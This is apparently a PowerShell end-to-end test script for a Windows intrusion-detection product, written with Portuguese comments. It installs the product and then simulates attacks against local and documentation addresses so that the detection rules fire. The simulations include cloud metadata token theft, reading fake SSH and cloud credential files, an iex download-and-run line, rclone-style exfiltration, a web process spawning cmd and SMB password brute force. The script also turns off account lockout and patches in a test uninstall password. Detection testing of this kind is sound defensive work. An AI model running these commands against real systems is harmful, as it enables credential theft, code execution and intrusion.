param([string]$Caso = 'cloud')
$ErrorActionPreference = 'Continue'
$raiz = (Get-Location).Path
try { Set-DisplayResolution -Width 1600 -Height 900 -Force } catch {}
$s = Join-Path $raiz 'saida'; $sv = Join-Path $s 'telas'; New-Item -ItemType Directory $sv -Force | Out-Null
function Nota($n, $b) { $t = ''; try { $t = & $b 2>&1 | Out-String -Width 400 } catch { $t = "ERRO: $_" }; [IO.File]::WriteAllText((Join-Path $s "$n.txt"), $t); Write-Host "== $n"; Write-Host $t }
$U = 'http://localhost:8787'
function Le($r) { $c = Invoke-WebRequest "$U/$r" -UseBasicParsing -TimeoutSec 90; [Text.Encoding]::UTF8.GetString($c.RawContentStream.ToArray()) | ConvertFrom-Json }
function Manda($r, $o, $senha) { $h = @{ 'X-MaisDetect' = '1' }; if ($senha) { $h['X-MaisDetect-Senha'] = $senha }
  $c = Invoke-WebRequest "$U/$r" -Method Post -Headers $h -ContentType 'application/json' -Body ([Text.Encoding]::UTF8.GetBytes(($o | ConvertTo-Json -Depth 6 -Compress))) -UseBasicParsing -TimeoutSec 300; [Text.Encoding]::UTF8.GetString($c.RawContentStream.ToArray()) | ConvertFrom-Json }
function Mostra-Logs($q) { $r = Le "api/logs?Quantos=300$q"; if ($r.Erro) { "ERRO: $($r.Erro)" }; "total $($r.Total)"; foreach ($x in $r.Itens) { "$($x.Quando) | R$($x.Regra) | $($x.Tipo) | $($x.Gravidade) | $($x.Acao) | $($x.Origem) | $($x.Mensagem)" } }
Nota '00-preparo' {
  "$((Get-CimInstance Win32_OperatingSystem).Caption) PS $($PSVersionTable.PSVersion)"
  foreach ($f in Get-ChildItem $raiz -Recurse -Include *.ps1,*.psm1,*.psd1) { $t = $null; $er = $null; [void][Management.Automation.Language.Parser]::ParseFile($f.FullName, [ref]$t, [ref]$er); if ($er) { "$($f.FullName): $($er[0].Message) linha $($er[0].Extent.StartLineNumber)" } }
  # So nesta maquina de teste: senha 'teste' e IP da propria maquina contando como de outra
  $f = "$raiz\mais-detect\MaisDetect.ps1"; $x = [IO.File]::ReadAllText($f); $y = $x.Replace('function Test-SenhaDesinstalar([string]$Senha) {', 'function Test-SenhaDesinstalar([string]$Senha) { return ($Senha -eq ''teste'')'); "senha: $($x -ne $y)"; [IO.File]::WriteAllText($f, $y, (New-Object Text.UTF8Encoding($true)))
  $f = "$raiz\mais-detect-protect\MaisDetect.Protect.psm1"; $x = [IO.File]::ReadAllText($f); $y = $x.Replace('$locais = @(Get-NetIPAddress -ErrorAction SilentlyContinue | ForEach-Object { [string]$_.IPAddress })', '$locais = @()').Replace('$s.Locais += ', '$null = ').Replace('{ $grupo = ''programa'' }', '{ $grupo = ''fora'' }'); "locais: $($x -ne $y)"; [IO.File]::WriteAllText($f, $y, (New-Object Text.UTF8Encoding($true)))
  net accounts /lockoutthreshold:0; net user testemd 'Xk9!teste-md' /add
  1..3 | ForEach-Object { netsh interface ipv4 add address name=1 addr=10.99.0.$_ mask=255.255.255.255 }
  # Limite de envio menor, para nao mandar 2 GB no teste
  $f = "$raiz\mais-detect-protect\MaisDetect.Protect.psm1"; $x = [IO.File]::ReadAllText($f); $y = $x.Replace('$script:MDEnvioLimite = 2GB', '$script:MDEnvioLimite = 30MB'); "limite: $($x -ne $y)"; [IO.File]::WriteAllText($f, $y, (New-Object Text.UTF8Encoding($true)))
  # Pastas de chaves falsas, antes de instalar a protecao
  foreach ($q in '.ssh\id_rsa', '.aws\credentials', '.oci\config') { $a = Join-Path $env:USERPROFILE $q; New-Item -ItemType Directory (Split-Path $a) -Force | Out-Null; if (-not (Test-Path $a)) { 'conteudo de teste' | Set-Content $a } }
  # Programinhas de teste
  New-Item -ItemType Directory 'C:\Users\Public\md', 'C:\md' -Force | Out-Null
  Add-Type -OutputType ConsoleApplication -OutputAssembly 'C:\md\peca.exe' -TypeDefinition @"
using System; using System.IO; using System.Net; using System.Net.Sockets; using System.Threading; using System.Diagnostics;
public static class P { public static void Main(string[] a) {
 if (a[0]=="liga") { var c=new TcpClient(); c.Connect(a[1],int.Parse(a[2])); Thread.Sleep(int.Parse(a[3])*1000); }
 if (a[0]=="de") { var c=new TcpClient(new IPEndPoint(IPAddress.Parse(a[1]),0)); c.Connect(a[2],int.Parse(a[3])); Thread.Sleep(int.Parse(a[4])*1000); }
 if (a[0]=="le") { Console.WriteLine(File.ReadAllText(a[1]).Length); }
 if (a[0]=="abre") { var i=new ProcessStartInfo(a[1],string.Join(" ",a,2,a.Length-2)); i.UseShellExecute=false; Process.Start(i).WaitForExit(20000); }
 if (a[0]=="recebe") { var l=new TcpListener(IPAddress.Parse(a[1]),int.Parse(a[2])); l.Start(); var c=l.AcceptTcpClient(); var b=new byte[65536]; var s=c.GetStream(); while(s.Read(b,0,b.Length)>0){} }
 if (a[0]=="envia") { var c=new TcpClient(); c.Connect(a[1],int.Parse(a[2])); var b=new byte[65536]; var s=c.GetStream(); for(int i=0;i<30;i++){ for(int k=0;k<40;k++) s.Write(b,0,b.Length); Thread.Sleep(1000);} }
 if (a[0]=="dorme") Thread.Sleep(int.Parse(a[1])*1000);
} }
"@
  Add-Type -OutputType WindowsApplication -ReferencedAssemblies System.ServiceProcess -OutputAssembly 'C:\md\svc.exe' -TypeDefinition 'using System.ServiceProcess; public class S : ServiceBase { public static void Main() { ServiceBase.Run(new S()); } }'
  Copy-Item C:\md\peca.exe C:\Users\Public\md\estranho.exe; Copy-Item C:\md\peca.exe C:\md\w3wp.exe; Copy-Item C:\md\peca.exe C:\md\rclone.exe
  New-Service -Name CobianTeste -DisplayName 'Cobian Backup de teste' -BinaryPathName C:\md\svc.exe -StartupType Automatic | Start-Service; (Get-Service CobianTeste).Status
  New-Item -ItemType Directory "$env:ProgramData\filezilla-server\Logs" -Force | Out-Null; [IO.File]::WriteAllText("$env:ProgramData\filezilla-server\Logs\fz.log", "inicio`r`n")
}
$d = 'C:\ProgramData\MaisDetect'; New-Item -ItemType Directory $d -Force | Out-Null; '{"Cliente":"Teste"}' | Set-Content "$d\config.json" -Encoding UTF8
Nota '01-instalar' { $t0 = Get-Date; $p = Start-Process cmd.exe -ArgumentList "/c call `"$raiz\mais-detect\Instalar-MaisDetect.cmd`" < NUL > `"$s\instalar-saida.txt`" 2>&1" -PassThru -WindowStyle Hidden; $null = $p.Handle; if ($p.WaitForExit(300000)) { "codigo $($p.ExitCode)" } else { 'NAO TERMINOU' }; "$([int]((Get-Date)-$t0).TotalSeconds) s"; (Invoke-WebRequest "$U/api/status" -UseBasicParsing).Headers['X-MaisDetect-Versao'] }
Nota '02-protecao' { $t0 = Get-Date; $r = Manda 'api/protecao/instalar' @{ ClientName = 'Teste'; ClientId = 'teste'; Allowlist = @('10.99.0.0/24'); IntervaloMinutos = 5; SemListas = $true; SemRansomware = $false; SemMineracao = $false }; $r | ConvertTo-Json -Compress
  while ($r.Andamento -and ((Get-Date) - $t0).TotalSeconds -lt 240) { Start-Sleep 3; $r = Le 'api/protecao/instalacao' }; $r | ConvertTo-Json -Compress; "$([int]((Get-Date)-$t0).TotalSeconds) s"
  foreach ($i in 1..40) { $p = Le 'api/protecao'; if ($p.Sentinela.Rodando) { break }; Start-Sleep 3 }; $p.Sentinela | Format-List }
# ---- Janela
Add-Type -AssemblyName System.Drawing, System.Windows.Forms, UIAutomationClient, UIAutomationTypes
Add-Type 'using System; using System.Runtime.InteropServices; public static class Mo { [DllImport("user32.dll")] public static extern bool SetCursorPos(int x,int y); [DllImport("user32.dll")] public static extern void mouse_event(int f,int x,int y,int d,int e); }'
$AE = [Windows.Automation.AutomationElement]; $TS = [Windows.Automation.TreeScope]
function Foto($n) { $b = [Windows.Forms.SystemInformation]::VirtualScreen; $i = New-Object Drawing.Bitmap $b.Width, $b.Height; $g = [Drawing.Graphics]::FromImage($i); $g.CopyFromScreen($b.X, $b.Y, 0, 0, $i.Size); $i.Save((Join-Path $sv "$n.png")); $g.Dispose(); $i.Dispose() }
function Janela([int]$seg = 5) { $fim = (Get-Date).AddSeconds($seg); $c = New-Object Windows.Automation.PropertyCondition($AE::NameProperty, 'Mais Detect'); do { foreach ($w in $AE::RootElement.FindAll($TS::Children, $c)) { if ($w.Current.FrameworkId -eq 'WPF') { return $w } }; Start-Sleep -Milliseconds 300 } while ((Get-Date) -lt $fim) }
# Procura por comeco do nome, na janela e nos dialogos dela; clica com o mouse de verdade
function Achar($nome, $pos = 0) { $w = Janela; if (-not $w) { return }; $l = @($w.FindAll($TS::Descendants, [Windows.Automation.Condition]::TrueCondition) | Where-Object { $_.Current.Name -like "$nome*" -and -not $_.Current.IsOffscreen -and $_.Current.BoundingRectangle.Width -gt 0 }); if ($l.Count -gt $pos) { $l[$pos] } }
function Clicar($nome, $pos = 0) { $e = Achar $nome $pos; if (-not $e) { return "NAO ACHEI: $nome" }; $r = $e.Current.BoundingRectangle; [void][Mo]::SetCursorPos([int]($r.X + $r.Width / 2), [int]($r.Y + $r.Height / 2)); Start-Sleep -Milliseconds 150; [Mo]::mouse_event(2, 0, 0, 0, 0); [Mo]::mouse_event(4, 0, 0, 0, 0); "clicou: $($e.Current.Name)" }
function Rolar($n) { [void][Mo]::SetCursorPos(900, 600); foreach ($i in 1..[Math]::Abs($n)) { [Mo]::mouse_event(0x800, 0, 0, 120 * [Math]::Sign($n), 0); Start-Sleep -Milliseconds 60 }; Start-Sleep 1 }

Nota '02b-central' {
  $dc = "$env:ProgramData\MaisDetectCentral"; New-Item -ItemType Directory $dc -Force | Out-Null
  $sal = [byte[]](1..16); $k = New-Object Security.Cryptography.Rfc2898DeriveBytes('senha-teste-1', $sal, 1000)
  [IO.File]::WriteAllText("$dc\config.json", (@{ Porta = 8800; Endereco = 'localhost'; MinutosSemResposta = 3; SenhaSal = [Convert]::ToBase64String($sal); SenhaIteracoes = 1000; SenhaHash = [Convert]::ToBase64String($k.GetBytes(32)) } | ConvertTo-Json -Compress))
  $t = powershell -NoProfile -ExecutionPolicy Bypass -File "$raiz\mais-detect-central\Servidor-Central.ps1" -NovoCliente Alfa | Out-String; $script:tok = [regex]::Match($t, 'md_[\w-]{20,}').Value; "token: $($tok.Length)"
  $p = Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$raiz\mais-detect-central\Instalar-Central.ps1`" -UrlPublica https://localhost:8443" -PassThru -WindowStyle Hidden -RedirectStandardOutput "$s\central-inst.txt"; $null = $p.Handle; "instalou: $($p.WaitForExit(120000)) $($p.ExitCode)"; Get-Content "$s\central-inst.txt"
  $script:pin = (Get-Content "$dc\config.json" -Raw -Encoding UTF8 | ConvertFrom-Json).CertPin; "pin $($pin.Length)"
  powershell -NoProfile -ExecutionPolicy Bypass -File "$raiz\mais-detect-central\agente\Enviar-Central.ps1" -Configurar -Url https://localhost:8443 -Token $tok -Pin $pin
}
$script:cur = @{}
function Troca($m, $ip, $extra = @{}) {
  $c = $script:cur[$m]; if (-not $c) { $c = @{ C = 0; S = '' } }
  $b = @{ Maquina = $m; Versao = '0.14.0'; Ips = @($ip); Estagios = @{ '40' = 'Observar'; '41' = 'Ativado'; '42' = 'Observar' }; Ataques = @(); Logons = @(); Retirados = @(); Cursor = $c.C; Serie = $c.S }; foreach ($q in $extra.Keys) { $b[$q] = $extra[$q] }
  $w = Invoke-WebRequest 'http://localhost:8800/api/troca' -Method Post -Headers @{ Authorization = "Bearer $tok" } -ContentType 'application/json' -Body ([Text.Encoding]::UTF8.GetBytes(($b | ConvertTo-Json -Depth 5 -Compress))) -UseBasicParsing -TimeoutSec 20
  $j = [Text.Encoding]::UTF8.GetString($w.RawContentStream.ToArray()) | ConvertFrom-Json; $script:cur[$m] = @{ C = $j.Cursor; S = $j.Serie }; $j
}
200..202 | ForEach-Object { netsh interface ipv4 add address name=1 addr=203.0.113.$_ mask=255.255.255.255 }   # depois de instalar: ficam fora da rede liberada
Start-Sleep 45
Nota '03-regras' { $r = Le 'api/regras'; "disponivel $($r.Disponivel) instalada $($r.Instalada)"; $r.Regras | Where-Object { $_.Id -ge 32 } | Format-Table Id, Estagio, Padrao, Nota, Titulo -AutoSize }
Nota '04-teste-inofensivo' { $r = Manda 'api/regras/testar' @{}; $t0 = Get-Date; while ($r.Andamento -and ((Get-Date) - $t0).TotalSeconds -lt 130) { Start-Sleep 3; $r = Le 'api/regras/testar' }; $r.Mensagem; $r.Itens | Format-List Rotulo, Resultado, Segundos, Detalhe }
Nota '05-normal' { "Uso normal: nada disto pode pausar programa nem bloquear IP"
  try { (Invoke-RestMethod 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' -Headers @{ Metadata = 'true' } -TimeoutSec 5).compute.osType } catch { "imds: $_" }
  powershell -NoProfile -Command "(Invoke-WebRequest https://api.github.com -UseBasicParsing).StatusCode"
  powershell -NoProfile -WindowStyle Hidden -Command "Get-Date"
  & git --version; & cmd /c "whoami & ipconfig" | Select-Object -First 2
  Start-Sleep 25; Mostra-Logs '' }
Nota '06-ataques' {
  function Vivo($n, $p) { if ($p.HasExited) { "$n saiu $($p.ExitCode)" } else { "$n vivo; threads suspensas: $(@($p.Threads | Where-Object { "$($_.WaitReason)" -eq 'Suspended' }).Count)/$($p.Threads.Count)" } }
  "R32 rede"; $a = Start-Process C:\Users\Public\md\estranho.exe 'liga 169.254.169.254 80 25' -PassThru -WindowStyle Hidden
  "R32 linha"; $b = Start-Process powershell "-NoProfile -WindowStyle Hidden -Command `"Start-Sleep 12; Invoke-RestMethod http://169.254.169.254/metadata/identity/oauth2/token -Headers @{Metadata='true'}`"" -PassThru -WindowStyle Hidden
  "R33"; & C:\md\peca.exe le "$env:USERPROFILE\.ssh\id_rsa"; cmd /c "type %USERPROFILE%\.aws\credentials"; $np = Start-Process notepad.exe "$env:USERPROFILE\.oci\config" -PassThru; Start-Sleep 2; $np | Stop-Process -Force
  "R34"; sc.exe stop CobianTeste | Out-Null
  "R35"; $c = Start-Process C:\md\peca.exe 'de 203.0.113.201 203.0.113.200 3389 15' -PassThru -WindowStyle Hidden; $c2 = Start-Process C:\md\peca.exe 'de 203.0.113.201 203.0.113.200 445 15' -PassThru -WindowStyle Hidden
  "R36"; $d1 = Start-Process C:\md\w3wp.exe 'abre cmd.exe /c whoami & ping -n 15 127.0.0.1' -PassThru -WindowStyle Hidden; & C:\md\w3wp.exe abre cmd.exe /c echo normal
  "R37"; $e1 = Start-Process powershell "-NoProfile -w hidden -Command `"Start-Sleep 12; iex (New-Object Net.WebClient).DownloadString('http://127.0.0.1:9/a.ps1')`"" -PassThru -WindowStyle Hidden
  "R39"; $f = Start-Process C:\md\rclone.exe 'dorme 15 copy C:\md remoto:pasta --transfers 4' -PassThru -WindowStyle Hidden
  $g = Start-Process C:\md\peca.exe 'recebe 203.0.113.200 7777' -PassThru -WindowStyle Hidden; Start-Sleep 1; $h = Start-Process C:\Users\Public\md\estranho.exe 'envia 203.0.113.200 7777' -PassThru -WindowStyle Hidden
  Start-Sleep 7; Vivo 'estranho' $a; Vivo 'metadados' $b; Vivo 'w3wp' $d1; Vivo 'escondido' $e1; Vivo 'rclone' $f; Get-Process cmd -ErrorAction SilentlyContinue | ForEach-Object { Vivo "cmd $($_.Id)" $_ }
  Start-Sleep 40; Mostra-Logs '' }
Nota '07-senha-certa' { "R38: 12 senhas erradas de 10.99.0.2 e depois a certa; e de 203.0.113.200"
  foreach ($ip in '10.99.0.2', '203.0.113.200') { foreach ($i in 1..12) { net use "\\$ip\IPC$" "errada$i" "/user:$env:COMPUTERNAME\testemd" 2>&1 | Out-Null }; net use "\\$ip\IPC$" 'Xk9!teste-md' "/user:$env:COMPUTERNAME\testemd" 2>&1 | Select-Object -First 1; Start-Sleep 2; net use "\\$ip\IPC$" /delete /y 2>&1 | Out-Null }
  Start-Sleep 40; Mostra-Logs '&Regra=38'; '---'; Mostra-Logs '&Tipo=For%C3%A7a%20bruta'
  Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4624, 4625 } -MaxEvents 6 | ForEach-Object { if ($_.Id -eq 4624) { "4624 $($_.Properties[5].Value) $($_.Properties[18].Value)" } else { "4625 $($_.Properties[5].Value) $($_.Properties[19].Value)" } } }
Nota '08-central' {
  $at = @(@{ Acao = 'x1'; Ip = '198.51.100.77'; Interno = $false; Regra = 21; Motivo = 'força bruta de teste'; Horas = 24 })
  $j = Troca 'SRV-OUTRA' '10.99.7.1' @{ Ataques = $at }; "outra recebe: $(($j.Bloquear | ForEach-Object { "$($_.Ip) de $($_.Maquina)" }) -join ', ')"
  $lo = @(@{ Conta = 'suporte'; Ip = '10.99.0.50'; Tipo = '3' }); foreach ($m in 'SRV-A', 'SRV-B', 'SRV-OUTRA') { $j = Troca $m '10.99.7.2' @{ Logons = $lo }; "$m avisos: $($j.Avisos.Texto)" }
  Start-Sleep 50; Mostra-Logs '&Regra=41'; "regra no firewall: $(@(Get-NetFirewallRule -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName -like 'Mais Detect: bloqueio*' -and (($_ | Get-NetFirewallAddressFilter).RemoteAddress -join ',') -match '198\.51\.100\.77' }).Count)"
  $j = Troca 'SRV-OUTRA' '10.99.7.1' @{ Retirados = @('x1') }; Start-Sleep 45; "depois de liberar: $(@(Get-NetFirewallRule -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName -like 'Mais Detect: bloqueio*' -and (($_ | Get-NetFirewallAddressFilter).RemoteAddress -join ',') -match '198\.51\.100\.77' }).Count)"
  "bloqueios vivos:"; Get-NetFirewallRule -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName -like 'MaisDetect*' -or $_.Group -like '*Mais*' } | ForEach-Object { $_.DisplayName }
  Get-Content "$d\registros\central-troca.json" }
Nota '09-parados' { Start-Sleep 330; "R34 (5 min parado) e R42 (3 min sem contato)"; Mostra-Logs '&Regra=34'; Mostra-Logs '&Regra=42'; Mostra-Logs '&Regra=40'; (Le 'api/regras').Regras | Where-Object { $_.Id -ge 40 } | Format-Table Id, Em30Dias, Nota -AutoSize }
Nota '10-janela' {
  Get-Process estranho, rclone, w3wp, notepad -ErrorAction SilentlyContinue | Stop-Process -Force
  Get-Process msedge, chrome -ErrorAction SilentlyContinue | Stop-Process -Force
  if (-not (Janela 3)) { Start-Process explorer.exe '"C:\Users\Public\Desktop\Mais Detect.lnk"' }; "janela: $([bool](Janela 60))"; Start-Sleep 6
  Clicar 'Regras'; Start-Sleep 4; Rolar -90; Foto '01-regras-fim'; Rolar 10; Foto '02-regras-cloud'; Clicar 'Logs'; Start-Sleep 5; Foto '03-logs'; Start-Process msedge 'http://localhost:8800'; Start-Sleep 8; Foto '04-central'
}
Nota '11-painel-central' { $ses = $null; $w = Invoke-WebRequest 'http://localhost:8800/api/login' -Method Post -Headers @{ 'X-MaisDetect' = '1' } -ContentType 'application/json' -Body '{"Senha":"senha-teste-1"}' -UseBasicParsing -SessionVariable ses
  $w = Invoke-WebRequest 'http://localhost:8800/api/cliente?id=alfa' -WebSession $ses -Headers @{ 'X-MaisDetect' = '1' } -UseBasicParsing; $j = [Text.Encoding]::UTF8.GetString($w.RawContentStream.ToArray()) | ConvertFrom-Json; $j.Troca | ConvertTo-Json -Depth 5; $j.Maquinas | Format-List Maquina, UltimoContato, Parada }
Nota '13-desempenho' { Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | ForEach-Object { "$($_.ProcessId) cpu $([int](($_.KernelModeTime + $_.UserModeTime) / 1e7)) s mem $([int]($_.WorkingSetSize / 1MB)) MB vida $([int]((Get-Date) - $_.CreationDate).TotalSeconds) s $($_.CommandLine)" } }
Nota '14-logs-fim' { Mostra-Logs '' }
Nota '15-desinstalar' { $r = Manda 'api/protecao/remover' @{} 'teste'; $r | ConvertTo-Json -Compress; Start-Sleep 60; foreach ($q in '.ssh', '.aws', '.oci') { $x = (Get-Acl (Join-Path $env:USERPROFILE $q) -Audit).Audit; "$q auditoria: $(@($x).Count)" } }
foreach ($f in Get-ChildItem $d, "$env:ProgramData\MaisDetectCentral" -Recurse -Include *.log) { Copy-Item $f.FullName (Join-Path $s ("log-" + $f.Name + '.txt')) -ErrorAction SilentlyContinue }
exit 0
